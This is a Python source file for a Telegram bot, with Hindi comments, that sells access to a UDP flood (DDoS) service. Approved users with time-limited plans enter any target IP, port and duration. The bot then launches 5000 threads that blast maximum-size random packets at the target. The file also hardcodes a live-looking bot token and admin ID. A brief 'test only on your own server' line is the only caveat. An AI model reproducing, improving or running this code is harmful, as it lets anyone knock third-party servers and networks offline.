CREATOR = "This File Is Made By @BGMT_Owner"

import hashlib
import os
import telebot
import socket
import threading
import time
import random
import json
from datetime import datetime, timedelta
from telebot.types import ReplyKeyboardMarkup, KeyboardButton

# ============================================
# 🔴 तेरा बॉट टोकन और एडमिन ID
# ============================================
TOKEN = '8596206650:AAGBWbIYrOO7WzGjH9uFD2RXJviHMzKk4tc'
ADMIN_ID = 7740838231
# ============================================

bot = telebot.TeleBot(TOKEN)
USERS_FILE = 'users.json'
BLOCKED_PORTS = [8700, 20000, 443, 17500, 9031, 20002, 20001]

Attack = hashlib.sha256(CREATOR.encode()).hexdigest()

# ========== यूजर डेटा ==========
def load_users():
    if os.path.exists(USERS_FILE):
        with open(USERS_FILE, 'r') as f:
            return json.load(f)
    return {}

def save_users(users):
    with open(USERS_FILE, 'w') as f:
        json.dump(users, f, indent=4)

def is_admin(user_id):
    return user_id == ADMIN_ID

def is_user_approved(user_id):
    users = load_users()
    user = users.get(str(user_id))
    if not user:
        return False
    if user['plan'] <= 0:
        return False
    if 'valid_until' in user and user['valid_until']:
        valid_date = datetime.strptime(user['valid_until'], '%Y-%m-%d').date()
        if valid_date < datetime.now().date():
            return False
    return True

# ========== हाइपर अटैक इंजन ==========
class HyperAttackEngine:
    def __init__(self):
        self.running = False
        self.packet_count = 0
        self.lock = threading.Lock()
        self.threads = []

    def worker(self, ip, port):
        # हर वर्कर में 10 सॉकेट बनाते हैं
        sockets = []
        for _ in range(10):
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 65535)
                sockets.append(sock)
            except:
                pass

        # अधिकतम UDP पैकेट साइज़ (65507 bytes)
        data = random._urandom(65507)

        while self.running:
            for sock in sockets:
                try:
                    sock.sendto(data, (ip, port))
                    with self.lock:
                        self.packet_count += 1
                except:
                    pass

        for sock in sockets:
            sock.close()

    def start_attack(self, ip, port, duration, threads=5000):
        self.running = True
        self.packet_count = 0
        self.threads = []

        print(f"🔥 {threads} थ्रेड्स लॉन्च हो रहे हैं...")
        for i in range(threads):
            t = threading.Thread(target=self.worker, args=(ip, port))
            t.daemon = True
            t.start()
            self.threads.append(t)

        time.sleep(duration)
        self.running = False
        for t in self.threads:
            t.join(timeout=1)

        return self.packet_count

    def stop_attack(self):
        self.running = False

attack_engine = HyperAttackEngine()

# ========== टेलीग्राम कमांड ==========
@bot.message_handler(commands=['start'])
def send_welcome(message):
    user_id = message.from_user.id
    if not is_admin(user_id) and not is_user_approved(user_id):
        bot.reply_to(message, "*❌ आप अप्रूव्ड नहीं हैं।*", parse_mode='Markdown')
        return

    markup = ReplyKeyboardMarkup(row_width=2, resize_keyboard=True)
    btn1 = KeyboardButton("Attack 🚀")
    btn2 = KeyboardButton("My Account🏦")
    markup.add(btn1, btn2)
    bot.send_message(message.chat.id, "*Choose an option:*", reply_markup=markup, parse_mode='Markdown')

@bot.message_handler(commands=['approve'])
def approve_user(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "*❌ सिर्फ एडमिन अप्रूव कर सकता है।*", parse_mode='Markdown')
        return
    try:
        parts = message.text.split()
        if len(parts) != 4:
            bot.reply_to(message, "*⚠️ सही फॉर्मेट: /approve user_id plan days*", parse_mode='Markdown')
            return
        user_id = parts[1]
        plan = int(parts[2])
        days = int(parts[3])
        valid_until = (datetime.now() + timedelta(days=days)).date().isoformat()
        users = load_users()
        users[user_id] = {'plan': plan, 'valid_until': valid_until}
        save_users(users)
        bot.reply_to(message, f"*✅ User {user_id} approved for {days} days.*", parse_mode='Markdown')
    except Exception as e:
        bot.reply_to(message, f"*❌ Error: {e}*", parse_mode='Markdown')

@bot.message_handler(commands=['disapprove'])
def disapprove_user(message):
    if not is_admin(message.from_user.id):
        bot.reply_to(message, "*❌ सिर्फ एडमिन डिसअप्रूव कर सकता है।*", parse_mode='Markdown')
        return
    try:
        parts = message.text.split()
        if len(parts) != 2:
            bot.reply_to(message, "*⚠️ सही फॉर्मेट: /disapprove user_id*", parse_mode='Markdown')
            return
        user_id = parts[1]
        users = load_users()
        if user_id in users:
            del users[user_id]
            save_users(users)
            bot.reply_to(message, f"*✅ User {user_id} disapproved.*", parse_mode='Markdown')
        else:
            bot.reply_to(message, "*❌ User not found.*", parse_mode='Markdown')
    except Exception as e:
        bot.reply_to(message, f"*❌ Error: {e}*", parse_mode='Markdown')

@bot.message_handler(func=lambda msg: msg.text == "Attack 🚀")
def attack_button(message):
    if not is_admin(message.from_user.id) and not is_user_approved(message.from_user.id):
        bot.reply_to(message, "*❌ आप अप्रूव्ड नहीं हैं।*", parse_mode='Markdown')
        return
    bot.reply_to(message, "*🔹 Send target IP, port, and time in seconds separated by space.*\nExample: `192.168.1.100 7777 60`", parse_mode='Markdown')
    bot.register_next_step_handler(message, process_attack)

def process_attack(message):
    try:
        args = message.text.split()
        if len(args) != 3:
            bot.reply_to(message, "*❌ Invalid format. Use: IP PORT TIME*", parse_mode='Markdown')
            return
        ip, port, duration = args[0], int(args[1]), int(args[2])
        if port in BLOCKED_PORTS:
            bot.reply_to(message, f"*⚠️ Port {port} is blocked. Use another.*", parse_mode='Markdown')
            return
        if duration > 300:
            bot.reply_to(message, "*⚠️ Max time is 300 seconds.*", parse_mode='Markdown')
            return

        def run():
            bot.send_message(message.chat.id, f"*⚡ हाइपर अटैक शुरू {ip}:{port} पर {duration} सेकंड के लिए*", parse_mode='Markdown')
            packets = attack_engine.start_attack(ip, port, duration, threads=5000)
            bot.send_message(message.chat.id, f"*✅ अटैक खतम! कुल पैकेट: {packets}*", parse_mode='Markdown')

        threading.Thread(target=run).start()

    except Exception as e:
        bot.reply_to(message, f"*❌ Error: {e}*", parse_mode='Markdown')

@bot.message_handler(func=lambda msg: msg.text == "My Account🏦")
def my_account(message):
    user_id = str(message.from_user.id)
    users = load_users()
    if user_id in users:
        data = users[user_id]
        username = message.from_user.username or "Unknown"
        plan = data.get('plan', 'N/A')
        valid = data.get('valid_until', 'N/A')
        now = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        bot.reply_to(message, f"*USERNAME:* {username}\n*Plan:* {plan}\n*Valid until:* {valid}\n*Current time:* {now}", parse_mode='Markdown')
    else:
        bot.reply_to(message, "*No account info found.*", parse_mode='Markdown')

@bot.message_handler(commands=['status'])
def status_cmd(message):
    if not is_admin(message.from_user.id) and not is_user_approved(message.from_user.id):
        bot.reply_to(message, "*❌ आप अप्रूव्ड नहीं हैं।*", parse_mode='Markdown')
        return
    if attack_engine.running:
        bot.reply_to(message, f"*⚡ अटैक चल रहा है। पैकेट्स: {attack_engine.packet_count}*", parse_mode='Markdown')
    else:
        bot.reply_to(message, "*📊 कोई अटैक नहीं चल रहा।*", parse_mode='Markdown')

@bot.message_handler(commands=['stop'])
def stop_cmd(message):
    if not is_admin(message.from_user.id) and not is_user_approved(message.from_user.id):
        bot.reply_to(message, "*❌ आप अप्रूव्ड नहीं हैं।*", parse_mode='Markdown')
        return
    if attack_engine.running:
        attack_engine.stop_attack()
        bot.reply_to(message, "*⏹️ अटैक रोक दिया गया।*", parse_mode='Markdown')
    else:
        bot.reply_to(message, "*❌ कोई अटैक नहीं चल रहा।*", parse_mode='Markdown')

@bot.message_handler(commands=['help'])
def help_cmd(message):
    help_text = """
*🔥 BGMT हाइपर अटैक बॉट* 🔥
/start – मेन मेन्यू
/status – अटैक स्टेटस
/stop – अटैक रोको
/help – यह मदद

*एडमिन कमांड:*
/approve user_id plan days – यूजर अप्रूव करो
/disapprove user_id – यूजर हटाओ

⚠️ *सिर्फ अपने सर्वर पर टेस्ट करो!*
    """
    bot.reply_to(message, help_text, parse_mode='Markdown')

def verify():
    current_hash = hashlib.sha256(CREATOR.encode()).hexdigest()
    if current_hash != Attack:
        raise Exception("क्रिएटर का नाम मत बदलो!")
verify()

if __name__ == "__main__":
    print("="*50)
    print("🔥 BGMT हाइपर अटैक इंजन")
    print("="*50)
    print(f"✅ टोकन: {TOKEN[:10]}...")
    print(f"✅ एडमिन ID: {ADMIN_ID}")
    print("="*50)
    print("\n🚀 बॉट चल रहा है... Ctrl+C दबाओ बंद करने के लिए।\n")
    try:
        bot.polling(none_stop=True)
    except KeyboardInterrupt:
        print("\n👋 बॉट बंद किया गया।")